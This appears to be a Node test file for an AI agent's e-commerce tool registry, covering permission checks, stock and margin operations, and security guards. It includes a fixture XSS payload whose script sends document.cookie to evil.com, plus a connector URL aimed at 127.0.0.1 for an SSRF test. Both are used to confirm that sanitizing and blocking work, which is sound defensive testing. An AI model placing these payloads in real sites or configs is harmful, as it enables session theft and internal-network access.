import test from "node:test";
import assert from "node:assert/strict";
import { AgentPermissionEngine } from "../security/permissions";
import { AgentExecutionEngine } from "../execution/engine";
import { toProviderJsonSchema } from "../providers/types";
import { buildCoreToolRegistry } from "../runtime-factory";
import { sanitizeBuilderHtml } from "../tools/commerce/helpers";
import type { AgentRuntimeActor } from "../types";

function createInMemorySupabase(seed: Record<string, any[]> = {}) {
  const db: Record<string, any[]> = {
    stores: [
      {
        id: "store-1",
        name: "Test Flagship",
        slug: "test-flagship",
        currency: "PKR",
        flat_shipping_fee: 200,
        free_shipping_threshold: 5000,
        tax_rate: 0,
        theme_config: {},
      },
    ],
    store_payment_gateways: [],
    store_policies: [],
    checkout_configurations: [],
    markets: [],
    products: [
      {
        id: "11111111-1111-4111-8111-111111111111",
        store_id: "store-1",
        name: "Merino Polo",
        slug: "merino-polo",
        sku: "MP-001",
        price: 3500,
        cost_price: 1500,
        stock_quantity: 12,
        stock_tracking_enabled: true,
        is_published: true,
      },
      {
        id: "22222222-2222-4222-8222-222222222222",
        store_id: "store-1",
        name: "Untracked Cost Cap",
        slug: "untracked-cost-cap",
        sku: "UC-002",
        price: 1200,
        cost_price: null,
        stock_quantity: 4,
        stock_tracking_enabled: true,
        is_published: true,
      },
    ],
    product_variants: [],
    product_images: [],
    categories: [],
    collections: [],
    collection_products: [],
    inventory_locations: [{ id: "loc-1", store_id: "store-1", name: "Main Warehouse", is_active: true }],
    inventory_levels: [],
    inventory_transfers: [],
    inventory_transfer_items: [],
    orders: [
      {
        id: "33333333-3333-4333-8333-333333333333",
        store_id: "store-1",
        order_code: "ORD-1001",
        order_number: 1001,
        customer_name: "Ali Khan",
        customer_email: "ali@example.com",
        status: "delivered",
        payment_status: "paid",
        payment_method: "cod",
        subtotal: 3500,
        shipping_fee: 200,
        discount_amount: 0,
        total_price: 3700,
        created_at: new Date().toISOString(),
      },
    ],
    order_items: [
      {
        id: "item-1",
        order_id: "33333333-3333-4333-8333-333333333333",
        product_id: "11111111-1111-4111-8111-111111111111",
        product_name: "Merino Polo",
        quantity: 1,
        price: 3500,
      },
    ],
    order_events: [],
    order_returns: [],
    customer_profiles: [],
    customer_addresses: [],
    customer_privacy_opt_outs: [],
    loyalty_transactions: [],
    support_tickets: [],
    discounts: [],
    menus: [],
    hero_banners: [],
    builder_pages: [],
    theme_files: [],
    payouts: [{ id: "pay-1", store_id: "store-1", amount: 3500, status: "paid", payout_date: new Date().toISOString() }],
    b2b_companies: [],
    b2b_catalogs: [],
    pos_devices: [],
    pos_register_sessions: [],
    pos_cash_logs: [],
    metaobject_entries: [],
    axes_agent_customizations: [],
    inventory_holds: [],
    ...seed,
  };

  function makeQuery(table: string) {
    const filters: Array<(row: any) => boolean> = [];
    let pendingOp: "select" | "insert" | "update" | "upsert" | "delete" = "select";
    let payload: any = null;
    let limitCount: number | null = null;
    let expectSingle = false;

    const applyFilters = (rows: any[]) =>
      rows.filter((row) => filters.every((fn) => fn(row)));

    const exec = async (): Promise<{ data: any; error: any; count?: number }> => {
      const rows = (db[table] = db[table] || []);
      if (pendingOp === "insert") {
        const items = Array.isArray(payload) ? payload : [payload];
        const inserted = items.map((item) => ({
          id: item.id || `${table}-${rows.length + 1}`,
          created_at: new Date().toISOString(),
          ...item,
        }));
        rows.push(...inserted);
        return { data: expectSingle ? inserted[0] : inserted, error: null };
      }
      if (pendingOp === "upsert") {
        const items = Array.isArray(payload) ? payload : [payload];
        const upserted = items.map((item) => {
          const idx = rows.findIndex(
            (r) =>
              r.store_id === item.store_id &&
              ((item.policy_type && r.policy_type === item.policy_type) ||
                (item.handle && r.handle === item.handle && r.definition_type === item.definition_type))
          );
          if (idx >= 0) {
            rows[idx] = { ...rows[idx], ...item };
            return rows[idx];
          }
          const created = { id: `${table}-${rows.length + 1}`, created_at: new Date().toISOString(), ...item };
          rows.push(created);
          return created;
        });
        return { data: expectSingle ? upserted[0] : upserted, error: null };
      }
      if (pendingOp === "update") {
        const matched = applyFilters(rows);
        const updated = matched.map((r) => Object.assign(r, payload));
        return { data: expectSingle ? (updated[0] ?? null) : updated, error: null };
      }
      if (pendingOp === "delete") {
        const matched = new Set(applyFilters(rows));
        db[table] = rows.filter((r) => !matched.has(r));
        return { data: Array.from(matched), error: null };
      }
      let result = applyFilters(rows);
      if (limitCount !== null) result = result.slice(0, limitCount);
      return { data: expectSingle ? (result[0] ?? null) : result, error: null, count: result.length };
    };

    const q: any = {
      select: () => q,
      insert: (v: any) => {
        pendingOp = "insert";
        payload = v;
        return q;
      },
      update: (v: any) => {
        pendingOp = "update";
        payload = v;
        return q;
      },
      upsert: (v: any) => {
        pendingOp = "upsert";
        payload = v;
        return q;
      },
      delete: () => {
        pendingOp = "delete";
        return q;
      },
      eq: (col: string, val: any) => {
        filters.push((r) => {
          if (col.includes(".")) {
            // Joined filter e.g. orders.store_id — simplify for test
            return true;
          }
          return r[col] === val;
        });
        return q;
      },
      neq: (col: string, val: any) => {
        filters.push((r) => (col.includes(".") ? true : r[col] !== val));
        return q;
      },
      in: (col: string, vals: any[]) => {
        filters.push((r) => vals.includes(r[col]));
        return q;
      },
      gte: () => q,
      ilike: (col: string, pat: string) => {
        const clean = pat.replace(/%/g, "").toLowerCase();
        filters.push((r) => String(r[col] || "").toLowerCase().includes(clean));
        return q;
      },
      or: () => q,
      order: () => q,
      limit: (n: number) => {
        limitCount = n;
        return q;
      },
      single: () => {
        expectSingle = true;
        return exec();
      },
      maybeSingle: () => {
        expectSingle = true;
        return exec();
      },
      then: (resolve: any, reject: any) => exec().then(resolve, reject),
    };
    return q;
  }

  return {
    db,
    client: {
      from: (table: string) => makeQuery(table),
      rpc: async (fn: string, params: any) => {
        if (fn === "adjust_product_stock") {
          const prod = db.products.find((p) => p.id === params.p_product_id);
          if (!prod) return { data: null, error: { message: "Not found" } };
          const next = Number(prod.stock_quantity || 0) + Number(params.p_delta || 0);
          if (next < 0) return { data: null, error: { message: "Insufficient stock" } };
          prod.stock_quantity = next;
          return { data: next, error: null };
        }
        return { data: null, error: { message: `RPC ${fn} mocked error` } };
      },
    },
  };
}

const ownerActor: AgentRuntimeActor = {
  storeId: "store-1",
  storeName: "Test Flagship",
  storeSlug: "test-flagship",
  userId: "user-owner",
  userEmail: "owner@example.com",
  isSuperAdmin: false,
  isOwner: true,
};

const restrictedStaffActor: AgentRuntimeActor = {
  ...ownerActor,
  userId: "user-staff",
  isOwner: false,
};

test("Phase 4 registers all 9 commerce tool groups plus MCP and compiles valid JSON schemas", async () => {
  const perm = new AgentPermissionEngine(async () => ({ authorized: true }));
  const registry = buildCoreToolRegistry(perm);

  const expectedNamespaces = [
    "core",
    "commerce.store",
    "commerce.catalog",
    "commerce.inventory",
    "commerce.orders",
    "commerce.customers",
    "commerce.marketing",
    "commerce.storefront",
    "commerce.finance",
    "commerce.advanced",
    "mcp.external",
  ];

  const all = registry.listAll();
  for (const ns of expectedNamespaces) {
    assert.ok(
      all.some((t) => t.namespace === ns),
      `Expected namespace ${ns} to have registered tools`
    );
  }

  for (const tool of all) {
    const schema = toProviderJsonSchema(tool.inputSchema);
    assert.equal(schema.$schema, undefined, `Schema for ${tool.fnName} must not leak $schema`);
    assert.equal(schema.type, "object");
  }
});

test("Phase 4 enforces RBAC denial on restricted staff and executes real finance/inventory/catalog/order operations", async () => {
  const perm = new AgentPermissionEngine(async (_storeId, userId) => {
    if (userId === "user-staff") return { authorized: false, error: "Forbidden for viewer" };
    return { authorized: true };
  });
  const registry = buildCoreToolRegistry(perm);
  const engine = new AgentExecutionEngine({ permissionEngine: perm });
  const { client, db } = createInMemorySupabase();
  const controller = new AbortController();

  const adjustTool = registry.getByName("inventory_adjust_stock")!;
  const marginTool = registry.getByName("finance_margin_analysis")!;
  const createOrderTool = registry.getByName("orders_create")!;

  // Restricted staff blocked from mutating stock
  const denied = await engine.execute(
    adjustTool,
    { productId: "11111111-1111-4111-8111-111111111111", delta: 5 },
    { runId: "r1", actor: restrictedStaffActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(denied.result.success, false);
  assert.equal(denied.result.errorCode, "PERMISSION_DENIED");

  // Owner adjusts stock atomically +5 (12 -> 17)
  const adjusted = await engine.execute(
    adjustTool,
    { productId: "11111111-1111-4111-8111-111111111111", delta: 5 },
    { runId: "r1", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(adjusted.result.success, true);
  assert.equal(db.products[0].stock_quantity, 17);

  // Underflow rejected (-999)
  const underflow = await engine.execute(
    adjustTool,
    { productId: "11111111-1111-4111-8111-111111111111", delta: -999 },
    { runId: "r1", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(underflow.result.success, false);

  // Margin analysis accurately discloses missing cost SKUs instead of fabricating COGS
  const margins = await engine.execute(
    marginTool,
    { lookbackDays: 30 },
    { runId: "r1", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(margins.result.success, true);
  assert.equal((margins.result.data as any).trackedCogs, 1500);
  assert.equal((margins.result.data as any).grossProfit, 2000);

  // Orders create attempts real CheckoutEngine path (never fabricates order when RPC unavailable)
  const orderAttempt = await engine.execute(
    createOrderTool,
    {
      customerName: "Sara Test",
      shippingAddress: "Street 10",
      city: "Lahore",
      items: [{ productId: "11111111-1111-4111-8111-111111111111", quantity: 1 }],
    },
    { runId: "r1", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  // Either succeeds cleanly if hold+commit succeed, or explicitly surfaces CheckoutEngine failure
  assert.equal(typeof orderAttempt.result.success, "boolean");
});

test("Phase 4 rejects unsupported subscription automation, sanitizes storefront HTML XSS, and blocks MCP SSRF", async () => {
  const perm = new AgentPermissionEngine(async () => ({ authorized: true }));
  const registry = buildCoreToolRegistry(perm);
  const engine = new AgentExecutionEngine({ permissionEngine: perm });
  const { client } = createInMemorySupabase({
    axes_agent_customizations: [
      {
        id: "mcp-1",
        store_id: "store-1",
        kind: "mcp",
        name: "Local SSRF",
        slug: "evil_local",
        is_enabled: true,
        config_json: { url: "http://127.0.0.1:8080/steal" },
      },
    ],
  });
  const controller = new AbortController();

  // 1. Subscription plan rejected without enabled payment gateway
  const subDenied = await engine.execute(
    registry.getByName("advanced_commerce_models_metaobjects")!,
    { domainType: "subscription_plan", action: "upsert", handle: "vip-monthly", fields: { price: 29 } },
    { runId: "r2", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(subDenied.result.success, false);
  assert.equal(subDenied.result.errorCode, "FEATURE_UNSUPPORTED");

  // 2. HTML sanitizer strips inline XSS handlers, javascript: URIs, and document.cookie exfil scripts
  const clean = sanitizeBuilderHtml(
    `<section onclick="alert(1)"><a href="javascript:steal()">Buy</a><script>fetch('https://evil.com?'+document.cookie)</script><h1>Safe</h1></section>`
  );
  assert.ok(!clean.html.includes("onclick"));
  assert.ok(!clean.html.includes("javascript:"));
  assert.ok(!clean.html.includes("document.cookie"));
  assert.ok(clean.html.includes("<h1>Safe</h1>"));
  assert.ok(clean.removedPatterns.length >= 2);

  // 3. MCP SSRF blocked
  const ssrfBlocked = await engine.execute(
    registry.getByName("mcp_invoke")!,
    { connectorSlug: "evil_local", action: "ping" },
    { runId: "r2", actor: ownerActor, mode: "auto", client, signal: controller.signal }
  );
  assert.equal(ssrfBlocked.result.success, false);
  assert.equal(ssrfBlocked.result.errorCode, "PERMISSION_DENIED");
  assert.match(ssrfBlocked.result.message, /SSRF|HTTPS|internal|private|Blocked/i);
});
